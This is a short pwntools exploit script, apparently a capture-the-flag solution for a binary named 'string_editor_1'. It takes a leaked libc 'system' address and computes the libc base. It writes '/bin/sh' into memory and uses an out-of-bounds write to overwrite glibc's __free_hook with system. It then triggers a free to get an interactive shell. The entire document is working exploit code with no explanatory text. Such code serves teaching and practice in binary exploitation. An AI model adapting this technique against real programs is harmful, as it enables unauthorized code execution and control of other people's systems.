from pwn import *
libc = ELF("/usr/lib/libc.so.6") # Or the provided libc
context.binary = exe = ELF("string_editor_1")
io = exe.process()
io.recvuntil(b"sponsors: ")
system = int(io.recvline().strip(), 0)
libc.address = system - libc.sym.system
io.sendline(b"\n".join(f"{i}\n".encode() + bytes([c]) for i, c in enumerate(b"/bin/sh\0")))
io.recvuntil("DEBUG: ")
leak = int(io.recvline().strip(), 0)
info(f"System: 0x{system:08x}")
info(f"Free hook: 0x{libc.sym.__free_hook:08x}")
info(f"Leak: 0x{leak:08x}")
info(f"First offset: 0x{libc.sym.__free_hook - leak}")
io.sendline(b"\n".join(f"{libc.sym.__free_hook - leak + i}\n".encode() + bytes([c]) for i, c in enumerate(p64(libc.sym.system))))
io.sendline(b"15")
io.clean()
io.interactive()
